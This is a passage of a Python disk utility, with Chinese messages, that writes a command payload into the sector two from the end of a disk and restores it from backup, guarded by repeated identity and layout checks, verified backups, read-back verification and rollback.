        raise IdentityMismatch('卸载后磁盘布局与卸载前不一致，已中止写入（未修改原盘）。')
    if len(orig) != bps or orig != orig_pre:
        try:
            f.close()
        except OSError:
            pass
        raise IdentityMismatch('卸载后目标扇区内容与卸载前不一致（可能换盘或外部写入），'
                               '已中止写入（未修改原盘）。')
    if state2 == 'occupied' and not allow_dedicated:
        try:
            f.close()
        except OSError:
            pass
        raise IOError('无法证明目标扇区空闲：%s。已拒绝写入（未修改原盘）。' % reason2)
    idle = state2 == 'idle'
    idle_reason = reason2

    # 提权端在扫描前独立收紧本工具已有备份目录/文件权限；失败即报告并中止
    try:
        _tighten_backup_permissions()
    except Exception as te:
        try:
            f.close()
        except OSError:
            pass
        raise IOError(str(te))
    # 按盘识别已有原件（不按 layout 静默当首次制作）：扫描不完整/损坏/多份/布局变化均明确处理
    usage = backup_usage(info, layout_sha)
    if usage['state'] in ('dir_error', 'uncertain', 'ambiguous'):
        try:
            f.close()
        except OSError:
            pass
        raise BackupStateError(usage['reason'] + '（未修改原盘）', usage['state'])
    existing_path = ''
    prev_backup_bytes = None
    has_confirmation = bool(overwrite_candidate or overwrite_state or overwrite_layout)
    if usage['state'] == 'none' and overwrite_backup and has_confirmation:
        try:
            f.close()
        except OSError:
            pass
        raise BackupConflict('确认绑定的备份候选已消失，已停止写入（未修改原盘），请重新操作',
                             'candidate_missing', '', layout_sha)
    if usage['state'] in ('needs_confirm', 'layout_changed'):
        token = usage.get('candidate') or ''
        if not overwrite_backup:
            try:
                f.close()
            except OSError:
                pass
            raise BackupConflict(usage['reason'], usage['state'], token, layout_sha)
        # 确认必须绑定具体候选、当时状态与当时实测磁盘布局；任一变化都要重新核对
        if (not overwrite_candidate or token.lower() != str(overwrite_candidate).lower()
                or not _state_confirmed(overwrite_state, usage['state'])
                or not overwrite_layout
                or str(overwrite_layout).lower() != layout_sha.lower()):
            try:
                f.close()
            except OSError:
                pass
            prefix = ('确认绑定的备份候选、状态或磁盘布局已发生变化，需要重新核对；'
                      if (overwrite_candidate or overwrite_state or overwrite_layout) else '')
            raise BackupConflict(prefix + usage['reason'], usage['state'], token, layout_sha)
        existing_path = usage['backups'][0][0]
        prev_backup_bytes = usage['backups'][0][3]

    buf = None
    backup_name = ''
    backup_path = ''
    archived_path = ''
    keep_new_backup = False
    err = None
    write_attempted = False
    try:
        if len(orig) != bps:
            raise IOError('读原扇区失败（只读到 %d / %d 字节），未写入；'
                          '写入=未执行；验证=未执行；回退=不需要' % (len(orig), bps))
        expected_post = bytearray(orig)
        expected_post[in_sector:in_sector + 512] = sec
        post_sha = _sha256_hex(expected_post)
        payload_sha = _sha256_hex(sec)
        backup_name, backup_path, backup_header = save_backup(
            orig, info, lba, in_sector, sector_off, dev,
            layout_sha, post_sha, payload_sha)
        # 写入前再次核对句柄身份、布局与目标块未被外部修改（此时尚未归档旧件）
        okr, whyr = _handle_matches(dev, info, f.fileno())
        if not okr:
            raise IdentityMismatch('写入前句柄身份复核失败：%s（未修改原盘）' % whyr)
        lay_r, _ = _layout_from_fd(f.fileno(), info)
        if not lay_r or not lay_r.get('valid') or lay_r['fingerprint'] != layout_sha:
            raise IdentityMismatch('写入前磁盘布局与筛选时不一致（未修改原盘）')
        if _pread_full(f.fileno(), bps, sector_off) != orig:
            raise IdentityMismatch('写入前目标块内容与读取时不一致（未修改原盘）')
        buf = bytearray(orig)
        buf[in_sector:in_sector + 512] = sec
        # 归档前核对当前旧活动备份仍等于扫描时已校验的原始字节
        if existing_path:
            try:
                with open(existing_path, 'rb') as pf:
                    cur_prev = pf.read()
            except Exception as pe:
                keep_new_backup = True
                raise IOError('读取原活动备份校验失败（%s），已中止写入（未修改原盘）：%s；'
                              '已保留本次可用新备份 %s，请人工核对'
                              % (existing_path, _err_text(pe), backup_path))
            if cur_prev != prev_backup_bytes:
                keep_new_backup = True
                raise IOError('原活动备份在扫描后发生变化（%s），已停止写入（未修改原盘），'
                              '已保留当前文件与本次可用新备份 %s，请人工核对'
                              % (existing_path, backup_path))
            try:
                archived_path = _archive_backup_old(existing_path)
            except Exception as ae:
                orig_ok = False
                try:
                    with open(existing_path, 'rb') as ef:
                        orig_ok = (ef.read() == prev_backup_bytes)
                except Exception:
                    orig_ok = False
                if not orig_ok:
                    keep_new_backup = True
                    raise IOError('归档旧原始备份失败，且无法确认原备份仍在（%s，未修改原盘）：%s；'
                                  '已保留本次可用新备份 %s，请人工核对'
                                  % (existing_path, _err_text(ae), backup_path))
                raise IOError('归档旧原始备份失败，已中止写入（未修改原盘）：%s' % ae)
            try:
                with open(archived_path, 'rb') as af:
                    arch_bytes = af.read()
            except Exception as ae2:
                keep_new_backup = True
                raise IOError('归档后读取旧备份校验失败（%s）：%s；已保留归档与本次新备份 %s，'
                              '请人工核对（未修改原盘）'
                              % (archived_path, _err_text(ae2), backup_path))
            if arch_bytes != prev_backup_bytes:
                keep_new_backup = True
                raise IOError('旧备份归档后内容校验失败（%s，与扫描时已校验原件不一致），已停止写入'
                              '（未修改原盘）；已保留归档旧件与本次可用新备份 %s，请人工核对'
                              % (archived_path, backup_path))
        write_attempted = True
        f.seek(sector_off)
        f.write(bytes(buf))
        f.flush()
        os.fsync(f.fileno())
    except Exception as e:
        err = e
    finally:
        try:
            f.close()
        except Exception as e:
            if err is None:
                err = e
    if err is not None:
        if not write_attempted:
            # 确定未写：默认删除本次新备份；归档后校验失败时保留可用新备份并报告路径
            rem = '' if keep_new_backup else (_remove_new_backup(backup_path) if backup_path else '')
            msg = str(err)
            if rem:
                msg += '；' + rem
            if isinstance(err, IdentityMismatch):
                raise err if not rem else IdentityMismatch(msg)
            if '未修改原盘' in msg or '未写入' in msg or '写入=未执行' in msg:
                raise err if isinstance(err, IOError) and not rem else IOError(msg)
            raise IOError('写盘前失败（%s）；写入=未执行；验证=未执行；回退=不需要' % msg)
        rb_code, rb = _rollback_block_ex(dev, info, used, sector_off, bps, orig,
                                         bytes(buf), layout_sha)
        rb_note = _rollback_backup_state(rb_code, rb, existing_path, archived_path,
                                         backup_path, prev_backup_bytes)
        reason_ex = _err_text(err)
        raise IOError('写 %s 失败（%s）；写入=失败；验证=未执行；回退=%s'
                      % (used, reason_ex, rb_note))

    verify_err = _verify_block(dev, info, used, sector_off, bps, bytes(buf))
    if verify_err:
        rb_code, rb = _rollback_block_ex(dev, info, used, sector_off, bps, orig,
                                         bytes(buf), layout_sha)
        rb_note = _rollback_backup_state(rb_code, rb, existing_path, archived_path,
                                         backup_path, prev_backup_bytes)
        raise IOError('回读校验失败：%s；写入=成功；验证=失败；回退=%s'
                      % (verify_err, rb_note))
    return dict(info=info, lba=lba, backup=backup_name, unmounted=um.get('before') or [],
                path=used, idle=idle, idle_reason=idle_reason,
                in_sector=in_sector, layout_sha256=layout_sha,
                overwritten=bool(existing_path),
                archive_old=archived_path,
                legacy_backup_files=usage.get('legacy_files') or [],
                write_state='成功', verify_state='一致（整块 %d 字节）' % bps,
                rollback_state='不需要')


def write_tail(dev: str, cmd: bytes, allow_dedicated: bool = False, expect: dict = None,
               overwrite_backup: bool = False, overwrite_candidate: str = None,
               overwrite_state: str = None, overwrite_layout: str = None):
    """只写磁盘 N-2 扇区；确认覆盖必须绑定具体候选、状态与当时实测布局。"""
    info = validate_target(dev)
    _check_expect(dev, info, expect)
    with _DiskLock(info):
        _recheck_frozen(dev, info, expect)
        return _write_locked(dev, info, cmd, allow_dedicated, expect, overwrite_backup,
                             overwrite_candidate, overwrite_state, overwrite_layout)


def _restore_locked(dev: str, info: dict, header, data: bytes, expect: dict):
    bps, sector_off, in_sector, lba = _geometry(info)
    validate_backup_for_disk(header, data, info, lba, in_sector, sector_off)
    data = bytes(data)
    layout_sha = header.get('layout_sha256')
    lay_now, cur_pre = _layout_snapshot(info, override=(sector_off, in_sector, data),
                                        read_target=True)
    if not lay_now or not lay_now.get('valid') or lay_now['fingerprint'] != layout_sha:
        raise IOError('磁盘分区布局已变化或无法确认（备份 %s，当前 %s），拒绝恢复；'
                      '写入=未执行；验证=未执行；回退=不需要'
                      % (str(layout_sha)[:12],
                         (lay_now or {}).get('fingerprint', '')[:12] or '未知'))
    meta_desc = _layout_meta_overlap(lay_now, sector_off, bps)
    if meta_desc:
        raise IOError('不支持的布局：目标扇区落在 %s，本版本禁止恢复覆盖 GPT 元数据的备份；'
                      '写入=未执行；验证=未执行；回退=不需要' % meta_desc)
    if len(cur_pre) != bps:
        raise IOError('读取当前目标块失败（%d/%d 字节），未写入；写入=未执行；验证=未执行；回退=不需要'
                      % (len(cur_pre), bps))

    ok, why = _same_device(dev, info)
    if not ok:
        raise IdentityMismatch('卸载前核对设备身份/几何失败：%s，已停止（未卸载未修改）。' % why)
    _check_expect(dev, info, expect)

    um = unmount_volumes(dev, info)
    if not um.get('ok') or um.get('rc') != 0 or um.get('after'):
        msg = um.get('msg') or ''
        raise IOError('卸载卷失败（rc=%s，仍有卷挂载：%s；%s）。已停止恢复（未修改原盘）'
                      % (um.get('rc'), ', '.join(um.get('after') or []) or '无', msg[:200]))
    try:
        f, used, _ = open_disk_write(info)
    except PermissionError:
        d = diagnose(dev)
        raise PermissionError(d.get('tcc_hint') or '两条写盘路径都被内核拒绝（见诊断日志）')

    ok, why = _handle_matches(dev, info, f.fileno())
    if not ok:
        try:
            f.close()
        except OSError:
            pass
        raise IdentityMismatch('设备身份/几何与确认时不一致（打开后核对：%s），已取消恢复（未修改原盘）。' % why)
    _check_expect(dev, info, expect)

    # 卸载后用已核实句柄复核布局、目标块
    lay2, _ = _layout_from_fd(f.fileno(), info, override=(sector_off, in_sector, data))
    if not lay2 or not lay2.get('valid') or lay2['fingerprint'] != layout_sha:
        try:
            f.close()
        except OSError:
            pass
        raise IOError('卸载后磁盘布局与备份记录不一致或无法确认，已拒绝恢复（未修改原盘）；'
                      '写入=未执行；验证=未执行；回退=不需要')
    cur = _pread_full(f.fileno(), bps, sector_off)
    if len(cur) != bps:
        try:
            f.close()
        except OSError:
            pass
        raise IOError('读取当前扇区失败（只读到 %d / %d 字节），未写入；'
                      '写入=未执行；验证=未执行；回退=不需要' % (len(cur), bps))
    if cur != cur_pre:
        try:
            f.close()
        except OSError:
            pass
        raise IdentityMismatch('卸载后目标扇区内容与卸载前不一致（可能换盘或外部写入），'
                               '已中止恢复（未修改原盘）。')

    new_block = None
    err = None
    write_attempted = False
    try:
        if bytes(cur) == data:
            pass
        else:
            post_err = verify_post_state(header, data, cur, in_sector, bps)
            if post_err:
                raise IOError('%s；写入=未执行；验证=未执行；回退=不需要' % post_err)
            okr, whyr = _handle_matches(dev, info, f.fileno())
            if not okr:
                raise IdentityMismatch('恢复写入前句柄身份复核失败：%s（未修改原盘）' % whyr)
            lay_r, _ = _layout_from_fd(f.fileno(), info, override=(sector_off, in_sector, data))
            if (not lay_r or not lay_r.get('valid')
                    or lay_r['fingerprint'] != layout_sha):
                raise IdentityMismatch('恢复写入前磁盘布局与筛选时不一致（未修改原盘）')
            if _pread_full(f.fileno(), bps, sector_off) != cur:
                raise IdentityMismatch('恢复写入前目标块内容与筛选时不一致（未修改原盘）')
            new_block = bytearray(cur)
            new_block[in_sector:in_sector + 512] = data[in_sector:in_sector + 512]
            write_attempted = True
            f.seek(sector_off)
            f.write(bytes(new_block))
            f.flush()
            os.fsync(f.fileno())
    except Exception as e:
        err = e
    finally:
        try:
            f.close()
        except Exception as e:
            if err is None:
                err = e
    if err is not None:
        if not write_attempted:
            msg = str(err)
            if isinstance(err, IdentityMismatch):
                raise err
            if '未写入' in msg or '写入=未执行' in msg:
                raise err if isinstance(err, IOError) else IOError(msg)
            raise IOError('恢复写盘前失败（%s）；写入=未执行；验证=未执行；回退=不需要' % msg)
        rb = _rollback_block(dev, info, used, sector_off, bps, cur, bytes(new_block), layout_sha)
        reason_ex = getattr(err, 'strerror', None) or err
        raise IOError('恢复写入失败（%s）；写入=失败；验证=未执行；回退=%s' % (reason_ex, rb))
    if not write_attempted:
        verify_err = _verify_block(dev, info, used, sector_off, bps, data)
        if verify_err:
            raise IOError('恢复后回读校验失败（已是原文）：%s；写入=未执行（已是原文）；验证=失败；回退=不需要'
                          % verify_err)
        return dict(lba=lba, path=used, in_sector=in_sector,
                    write_state='未执行（已是原文）',
                    verify_state='一致（整块 %d 字节）' % bps, rollback_state='不需要')

    verify_err = _verify_block(dev, info, used, sector_off, bps, bytes(new_block))
    if verify_err:
        rb = _rollback_block(dev, info, used, sector_off, bps, cur, bytes(new_block), layout_sha)
        raise IOError('恢复后回读校验失败：%s；写入=成功；验证=失败；回退=%s'
                      % (verify_err, rb))
    return dict(lba=lba, path=used, in_sector=in_sector,
                write_state='成功', verify_state='一致（整块 %d 字节）' % bps,
                rollback_state='不需要')


def restore_sector(dev: str, header, data: bytes, expect: dict = None):
    """直接恢复接口：设备级锁 + 冻结身份 + 复核后恢复。"""
    info = validate_target(dev)
    _check_expect(dev, info, expect)
    with _DiskLock(info):
        _recheck_frozen(dev, info, expect)
        _tighten_backup_permissions()
        return _restore_locked(dev, info, header, data, expect)


def restore_auto(dev: str, expect: dict = None, bak_path: str = None):
    """恢复入口：设备级锁覆盖期望核对、唯一原件选择/解析、复核、变更、验证、回退全程。"""
    info = validate_target(dev)
    _check_expect(dev, info, expect)
    with _DiskLock(info):
        _recheck_frozen(dev, info, expect)
        _tighten_backup_permissions()
        if bak_path:
            if not os.path.exists(bak_path):
                raise ValueError('备份文件不存在：%s' % bak_path)
            try:
                with open(bak_path, 'rb') as f:
                    header, data = parse_backup(f.read())
            except Exception as be:
                raise ValueError('备份文件 %s 不可用：%s' % (bak_path, be))
            bps = int(info['bps'] or 512)
            sector_off, in_sector, lba = _payload_offset(int(info['total_bytes']), bps)
            validate_backup_for_disk(header, data, info, lba, in_sector, sector_off)
            path = bak_path
            legacy_files = []
            try:
                sc = _scan_backup_records(info)
                legacy_files = [p for p, _ in sc.get('legacy_files', [])]
            except Exception:
                legacy_files = []
        else:
            path, header, data = find_backup_for_disk(dev, info)
            # 自动模式以最终扫描为准：扫描错误、不确定项、多份候选或已选原件变化都必须停写
            try:
                final_scan = _scan_backup_records(info)
            except Exception as fe:
                raise ValueError('恢复前复核备份目录失败（%s）；已停止恢复，请人工核对'
                                 % _err_text(fe))
            if final_scan['scan_error']:
                raise ValueError('恢复前复核备份目录失败（%s）；已停止恢复，请人工核对'
                                 % final_scan['scan_error'])
            if final_scan['uncertain']:
                detail = '；'.join('%s：%s' % (os.path.basename(p), r)
                                  for p, r in final_scan['uncertain'][:5])
                raise ValueError('恢复前复核发现无法核实/损坏的候选（%s）；已停止恢复，请人工核对'
                                 % detail)
            if len(final_scan['same']) != 1:
                raise ValueError('恢复前复核发现该盘原始备份数量已变化（%d 份，首次选定 %s）；'
                                 '无法确认唯一性，已停止恢复，请人工核对'
                                 % (len(final_scan['same']), os.path.basename(path)))
            cur_path, cur_header, cur_data, _cur_raw = final_scan['same'][0]
            if (os.path.abspath(cur_path) != os.path.abspath(path)
                    or cur_header != header or cur_data != data):
                raise ValueError('恢复前复核发现已选原始备份与首次扫描不一致（首次 %s，当前 %s）；'
                                 '已停止恢复，请人工核对'
                                 % (os.path.basename(path), os.path.basename(cur_path)))
            legacy_files = [p for p, _ in final_scan['legacy_files']]
        r = _restore_locked(dev, info, header, data, expect)
        r['backup'] = path
        r['legacy_backup_files'] = legacy_files
        return r
